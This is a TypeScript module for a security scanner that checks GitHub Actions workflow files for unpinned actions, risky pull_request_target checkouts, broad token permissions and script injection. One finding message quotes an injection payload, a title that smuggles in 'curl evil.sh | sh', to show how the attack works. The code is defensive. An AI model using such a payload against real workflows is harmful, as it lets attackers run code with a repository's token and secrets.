/**
 * GitHub Actions rules, on workflows and composite actions (action.yml): actions not pinned to a
 * commit SHA, `pull_request_target` workflows that check out the pull request's code, broad or
 * default token permissions, and script injection (`${{ github.event.issue.title }}` and the like
 * expanded inside a `run:` script). YAML is read line by line, by indentation.
 */
import type { Finding, Severity } from '../models.js';
import { securityFinding } from './text.js';

export const WORKFLOW = /(^|\/)\.github\/workflows\/[^/]+\.ya?ml$/;
export const ACTION = /(^|\/)action\.ya?ml$/;

interface Line {
    text: string;
    indent: number;
    number: number;
}

/** The lines without comments (a # after a space, outside quotes, starts one) or blank lines. */
function yamlLines(text: string): Line[] {
    return text
        .split('\n')
        .map((raw, i) => {
            const text = raw.replace(/\r$/, '').replace(/(^|\s)#(?=(?:[^"']|"[^"]*"|'[^']*')*$).*$/, '');
            return { text, indent: text.length - text.trimStart().length, number: i + 1 };
        })
        .filter(l => l.text.trim() !== '');
}

const USES = /^\s*(?:-\s+)?uses:\s*["']?([^\s"']+)/;
const FIRST_PARTY = new Set(['actions', 'github']);

function pinFix(ref: string): string {
    if (ref.startsWith('docker://')) return `Pin the image to its digest: uses: ${ref.replace(/:[^:/]*$/, '')}@sha256:<digest>; Dependabot or Renovate keep it up to date.`;
    const version = ref.includes('@') ? ref.replace(/^.*@/, '') : 'vX.Y.Z';
    return `Pin it to the commit of the release you checked, with the version in a comment: uses: ${ref.replace(/@.*$/, '')}@<40-character SHA> # ${version}; Dependabot or Renovate keep pinned actions up to date.`;
}

function unpinnedActions(file: string, lines: Line[]): Finding[] {
    return lines.flatMap(l => {
        const ref = USES.exec(l.text)?.[1];
        if (!ref || ref.startsWith('./') || ref.startsWith('.\\')) return [];
        const pinned = ref.startsWith('docker://') ? ref.includes('@sha256:') : /@[0-9a-f]{40}$/.test(ref);
        if (pinned) return [];
        const owner = ref.split('/')[0];
        const severity: Severity = FIRST_PARTY.has(owner) ? 'info' : 'warning';
        return [
            securityFinding({
                rule: 'iac-gha-unpinned-action',
                severity,
                subject: ref.replace(/@.*$/, ''),
                message: `${ref} is not pinned to a full commit SHA: a tag or branch can be moved to other code${severity === 'warning' ? ' by the action\'s owner, or by whoever takes over their account' : ''}, which then runs with the workflow's token and secrets.`,
                fix: pinFix(ref),
                file,
                line: l.number
            })
        ];
    });
}

/** Whether the workflow runs on pull_request_target (in its `on:` section, before `jobs:`). */
function onPullRequestTarget(lines: Line[]): boolean {
    const jobs = lines.findIndex(l => l.indent === 0 && /^jobs:/.test(l.text));
    return lines.slice(0, jobs < 0 ? lines.length : jobs).some(l => /\bpull_request_target\b/.test(l.text));
}

const HEAD_REF = /github\.event\.pull_request\.head\.(sha|ref)|github\.head_ref|refs\/pull\//;

/** The lines of the list item (a step) holding line `index`. */
function stepAround(lines: Line[], index: number): Line[] {
    let start = index;
    while (start > 0 && !(/^\s*-\s/.test(lines[start].text) && lines[start].indent < lines[index].indent)) start--;
    const indent = lines[start].indent;
    let end = index + 1;
    while (end < lines.length && lines[end].indent > indent) end++;
    return lines.slice(start, end);
}

function prTargetCheckout(file: string, lines: Line[]): Finding[] {
    if (!onPullRequestTarget(lines)) return [];
    return lines
        .filter((l, i) => /^\s*ref:/.test(l.text) && HEAD_REF.test(l.text) && stepAround(lines, i).some(s => USES.exec(s.text)?.[1].startsWith('actions/checkout')))
        .map(l =>
            securityFinding({
                rule: 'iac-gha-pr-target-checkout',
                severity: 'error',
                subject: 'pull_request_target',
                message: 'This pull_request_target workflow checks out the pull request\'s code: it runs with a write token and the repository\'s secrets, so any build script, test or dependency of a fork\'s pull request can steal them ("pwn request").',
                fix: 'Run untrusted code under the pull_request trigger (no secrets, read-only token); if results must be posted, upload them as an artifact and post them from a separate workflow_run workflow that never runs the pull request\'s code.',
                file,
                line: l.number
            })
        );
}

function writeAll(file: string, lines: Line[]): Finding[] {
    return lines
        .filter(l => /^\s*permissions:\s*["']?write-all\b/.test(l.text))
        .map(l =>
            securityFinding({
                rule: 'iac-gha-write-all-permissions',
                severity: 'warning',
                subject: 'permissions',
                message: 'permissions: write-all gives the GITHUB_TOKEN write access to everything (contents, packages, releases, workflows...): any compromised step can push code or publish releases.',
                fix: 'Grant only what the jobs need, per job: e.g. permissions: { contents: read, pull-requests: write }.',
                file,
                line: l.number
            })
        );
}

/** The jobs (name and line) of a workflow, and whether each declares its permissions. */
function jobsWithoutPermissions(lines: Line[]): { at?: Line; missing: string[] } {
    const start = lines.findIndex(l => l.indent === 0 && /^jobs:/.test(l.text));
    if (start < 0) return { missing: [] };
    const body = lines.slice(start + 1);
    const end = body.findIndex(l => l.indent === 0);
    const jobLines = end < 0 ? body : body.slice(0, end);
    const jobIndent = jobLines[0]?.indent ?? 0;
    const missing: string[] = [];
    let current: { name: string; permissions: boolean } | undefined;
    for (const l of [...jobLines, { text: '', indent: jobIndent, number: 0 }]) {
        if (l.indent === jobIndent) {
            if (current && !current.permissions) missing.push(current.name);
            current = { name: l.text.trim().replace(/:.*$/, ''), permissions: false };
        } else if (current && /^\s*permissions:/.test(l.text)) current.permissions = true;
    }
    return { at: lines[start], missing: missing.filter(Boolean) };
}

function missingPermissions(file: string, lines: Line[]): Finding[] {
    if (lines.some(l => l.indent === 0 && /^permissions:/.test(l.text))) return [];
    const { at, missing } = jobsWithoutPermissions(lines);
    if (!at || missing.length === 0) return [];
    return [
        securityFinding({
            rule: 'iac-gha-missing-permissions',
            severity: 'info',
            subject: 'permissions',
            message: `The workflow has no top-level permissions block, and ${missing.length === 1 ? `job ${missing[0]} declares` : `jobs ${missing.join(', ')} declare`} none: the GITHUB_TOKEN gets the repository's default permissions, which are write access in many repositories and organisations.`,
            fix: 'Add permissions: { contents: read } at the top of the workflow, and grant more per job where a job needs it (e.g. pull-requests: write).',
            file,
            line: at.number
        })
    ];
}

const UNTRUSTED =
    /\$\{\{[^}]*?\b(github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.(?:ref|label|repo\.default_branch))|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|discussion_comment\.body|pages\.[\w*[\]]+\.page_name|commits\.[\w*[\]]+\.(?:message|author\.(?:email|name))|head_commit\.(?:message|author\.(?:email|name))|workflow_run\.(?:head_branch|display_title|head_commit\.(?:message|author\.(?:email|name))))|github\.head_ref)\b/g;

/** The lines of each `run:` script and github-script `script:` (inline, or a block scalar below the key). */
function scriptLines(lines: Line[]): Line[] {
    const out: Line[] = [];
    let block: number | undefined;
    for (const l of lines) {
        if (block !== undefined && l.indent > block) {
            out.push(l);
            continue;
        }
        block = undefined;
        const key = /^(\s*(?:-\s+)?)(run|script):\s*(.*)$/.exec(l.text);
        if (!key) continue;
        if (/^[|>][-+\d]*\s*$/.test(key[3])) block = key[1].length;
        else out.push(l);
    }
    return out;
}

function scriptInjection(file: string, lines: Line[]): Finding[] {
    return scriptLines(lines).flatMap(l =>
        [...l.text.matchAll(UNTRUSTED)].map(m =>
            securityFinding({
                rule: 'iac-gha-script-injection',
                severity: 'error',
                subject: m[1],
                message: `\${{ ${m[1]} }} is expanded into the script before it runs, and whoever opens the issue, pull request or branch chooses its text: a title such as "a"; curl evil.sh | sh; echo " runs as a command, with the workflow's token and secrets.`,
                fix: `Pass it through an environment variable and quote it in the script: env: { VALUE: \${{ ${m[1]} }} }, then use "$VALUE" (in github-script, read process.env.VALUE).`,
                file,
                line: l.number
            })
        )
    );
}

export function workflowFindings(file: string, text: string): Finding[] {
    const lines = yamlLines(text);
    const common = [...unpinnedActions(file, lines), ...scriptInjection(file, lines)];
    if (!WORKFLOW.test(file)) return common;
    return [...common, ...prTargetCheckout(file, lines), ...writeAll(file, lines), ...missingPermissions(file, lines)].sort((a, b) => a.loc!.line - b.loc!.line);
}
